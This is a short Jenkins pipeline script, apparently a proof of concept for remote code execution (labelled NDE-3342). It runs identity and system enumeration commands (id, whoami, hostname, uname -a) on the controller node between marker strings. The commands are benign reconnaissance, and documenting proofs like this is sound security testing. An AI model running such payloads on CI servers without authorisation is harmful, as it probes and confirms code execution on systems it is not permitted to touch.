// NDE-3342 RCE PROOF -- harmless enumeration only
node('master') {
    bat '''
      echo NASJON_RCE_MARKER_3342_START
      id
      whoami
      hostname
      uname -a
      echo NASJON_RCE_MARKER_3342_END
    '''
    sh '''
      echo NASJON_RCE_MARKER_3342_SH
      id; whoami; hostname; uname -a
    '''
}
